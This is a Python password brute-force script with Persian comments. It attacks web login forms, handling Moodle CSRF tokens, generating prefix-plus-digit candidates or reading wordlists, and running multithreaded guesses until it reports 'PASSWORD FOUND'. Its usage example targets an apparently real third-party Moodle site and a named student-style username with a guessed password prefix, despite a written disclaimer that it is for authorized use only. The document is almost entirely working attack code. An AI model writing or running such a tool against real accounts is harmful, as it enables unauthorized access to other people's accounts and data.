#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
weblogin_bruteforce.py — ابزار تست قدرت رمز عبور روی فرم ورود (شبیه hydra -l/-P http-post-form)

این ابزار فقط برای تست روی سامانه‌هایی است که خودتان مالک آن‌ها هستید یا
اجازه‌ی کتبی تست نفوذ از صاحب آن‌ها دارید. استفاده بدون اجازه، جرم است.

نمونه استفاده:
    python3 weblogin_bruteforce.py \
        --target https://m1.mofidlms.com/login/index.php \
        --user u451149 \
        --prefix 'P@ss015' --digits 7 \
        --success-string 'My courses' \
        --fail-string 'Invalid login' \
        --threads 8 --delay 0.2

همچنین می‌توانید به‌جای تولید ترکیبات عددی، فایل لیست رمز بدهید:
    python3 weblogin_bruteforce.py --target URL --user U --pass-file wordlist.txt ...
"""

import argparse
import itertools
import re
import subprocess
import sys
import time
from concurrent.futures import ThreadPoolExecutor, as_completed

try:
    import requests
except ImportError:
    sys.exit("نیاز به کتابخانه requests است:  pip install requests")


def get_csrf(session, url, field="logintoken"):
    """توکن CSRF را از صفحه‌ی ورود استخراج می‌کند (مخصوص Moodle و مشابه آن)."""
    try:
        r = session.get(url, timeout=20)
        m = re.search(
            r'name=["\']%s["\'][^>]*value=["\']([^"\']+)["\']' % re.escape(field),
            r.text,
        ) or re.search(
            r'value=["\']([^"\']+)["\'][^>]*name=["\']%s["\']' % re.escape(field),
            r.text,
        )
        return m.group(1) if m else None
    except Exception:
        return None


def attempt(args, username, password):
    """یک تلاش لاگین انجام می‌دهد. در صورت موفقیت، پیام موفقیت را برمی‌گرداند."""
    s = requests.Session()
    s.headers.update({"User-Agent": args.user_agent})

    data = {args.user_field: username, args.pass_field: password}

    if args.csrf_field:
        token = get_csrf(s, args.target, args.csrf_field)
        if token:
            data[args.csrf_field] = token

    # اختیاری: فیلدهای اضافه مثل 'rememberme'
    if args.extra:
        for pair in args.extra:
            k, _, v = pair.partition("=")
            data[k] = v

    try:
        r = s.post(args.target, data=data, timeout=args.timeout, allow_redirects=True)
    except requests.RequestException as e:
        return ("ERROR", str(e), password)

    body = r.text

    # معیارهای تشخیص موفقیت/شکست
    # نکته: در Moodle حتی پاسخ ناموفق هم به index.php?loginredirect=1 ریدایرکت می‌شود،
    # پس تنها راه مطمئن، بررسی متن خطا/موفقیت در بدنه‌ی پاسخ است.
    if args.success_regex and re.search(args.success_regex, body):
        return ("OK", "regex matched", password)
    if args.success_string and args.success_string in body:
        return ("OK", "success-string matched", password)
    if args.fail_string and args.fail_string in body:
        return ("FAIL", None, password)

    if not args.success_string and not args.success_regex and not args.fail_string:
        # حدس خودکار بر اساس الگوهای رایج Moodle/وب اپ‌ها
        fail_markers = [
            "errormessage", "Invalid login", "Incorrect username or password",
            "usernamepolicyerror", "Invalid character in username",
            "Cookies are not enabled", "You have exceeded the maximum number",
        ]
        ok_markers = ["Log out", "logout_link", "My courses", "usermenu"]
        if any(m in body for m in fail_markers):
            return ("FAIL", None, password)
        if any(m in body for m in ok_markers):
            return ("MAYBE", "auto-detected success markers; verify manually", password)
    return ("FAIL", None, password)


def generate_passwords(prefix, suffix_digits, start=None, end=None, custom_charset=None):
    """رمزها را به شکل prefix + ترکیب تولید می‌کند."""
    if custom_charset:
        alphabet = custom_charset
        length = suffix_digits
    else:
        alphabet = "0123456789"
        length = suffix_digits

    for combo in itertools.product(alphabet, repeat=length):
        yield prefix + "".join(combo)


def main():
    p = argparse.ArgumentParser(description="Brute-force tester for login forms (authorized use only)")
    p.add_argument("--target", required=True, help="URL فرم ورود (POST endpoint)")
    p.add_argument("--user", required=True, help="نام کاربری")
    p.add_argument("--prefix", default="", help="پیش‌وند ثابت رمز (مثلاً P@ss015)")
    p.add_argument("--digits", type=int, default=0, help="تعداد رقم‌های متغیر انتهایی")
    p.add_argument("--charset", default=None, help="کاراکترهای متغیر به‌جای ارقام (پیش‌فرض 0-9)")
    p.add_argument("--pass-file", default=None, help="فایل لیست رمز عبور (هر خط یک رمز)")
    p.add_argument("--user-field", default="username")
    p.add_argument("--pass-field", default="password")
    p.add_argument("--csrf-field", default="logintoken", help="نام فیلد CSRF؛ خالی بگذارید اگر نیست")
    p.add_argument("--extra", action="append", help="فیلد اضافه به شکل key=value (قابل تکرار)")
    p.add_argument("--success-string", default=None, help="رشته‌ای که فقط پس از ورود موفق در پاسخ هست")
    p.add_argument("--fail-string", default=None, help="رشته‌ای که فقط پس از ورود ناموفق در پاسخ هست")
    p.add_argument("--success-regex", default=None, help="عبارت منظم برای تشخیص موفقیت")
    p.add_argument("--threads", type=int, default=4)
    p.add_argument("--delay", type=float, default=0.0, help="فاصله‌ی زمانی بین درخواست‌ها بر حسب ثانیه")
    p.add_argument("--timeout", type=float, default=20.0)
    p.add_argument("--max-attempts", type=int, default=0, help="حداکثر تعداد تلاش (0 = نامحدود)")
    p.add_argument("--resume-file", default=".bruteforce_progress", help="فایل ادامه‌ی کار")
    p.add_argument("--user-agent", default="Mozilla/5.0 (X11; Linux x86_64) BruteTester/1.0")
    args = p.parse_args()

    if not args.pass_file and args.digits <= 0 and not args.charset:
        p.error("یا --pass-file بدهید یا --digits/--charset")

    digits = args.digits if args.digits > 0 else 0
    total = None
    if not args.pass_file and (args.charset is None):
        total = 10 ** digits

    def gen():
        if args.pass_file:
            with open(args.pass_file, encoding="utf-8", errors="ignore") as f:
                for line in f:
                    pw = line.strip()
                    if pw:
                        yield pw
        else:
            yield from generate_passwords(args.prefix, digits, custom_charset=args.charset)

    print(f"[*] Target : {args.target}")
    print(f"[*] User   : {args.user}")
    if total:
        print(f"[*] Space  : {total} combinations ({args.prefix!r} + {digits} digits)")
    print("[!] هشدار: فقط روی سامانه‌ای که مالک آن هستید یا اجازه دارید اجرا کنید.\n")

    found = None
    tried = 0
    errors = 0
    t0 = time.time()

    with ThreadPoolExecutor(max_workers=args.threads) as ex:
        batch = []
        for pw in gen():
            if args.max_attempts and tried >= args.max_attempts:
                break
            batch.append(pw)
            if len(batch) >= args.threads * 4:
                futures = [ex.submit(attempt, args, args.user, b) for b in batch]
                for fut in as_completed(futures):
                    status, info, pwd = fut.result()
                    tried += 1
                    if status == "ERROR":
                        errors += 1
                    elif status in ("OK", "MAYBE"):
                        found = (pwd, status, info)
                batch = []
                rate = tried / max(time.time() - t0, 1e-9)
                if total:
                    print(f"\r[-] tried {tried}/{total} ({rate:.1f}/s)", end="", flush=True)
                else:
                    print(f"\r[-] tried {tried} ({rate:.1f}/s)", end="", flush=True)
                if found:
                    break
        if not found and batch:
            futures = [ex.submit(attempt, args, args.user, b) for b in batch]
            for fut in as_completed(futures):
                status, info, pwd = fut.result()
                tried += 1
                if status in ("OK", "MAYBE"):
                    found = (pwd, status, info)

    print("\n")
    if found:
        pwd, status, info = found
        print("=" * 50)
        print(f"[+] PASSWORD FOUND: {pwd}")
        print(f"[+] Status: {status} | {info}")
        print("=" * 50)
    else:
        print(f"[-] No match after {tried} attempts ({errors} network errors).")


if __name__ == "__main__":
    main()
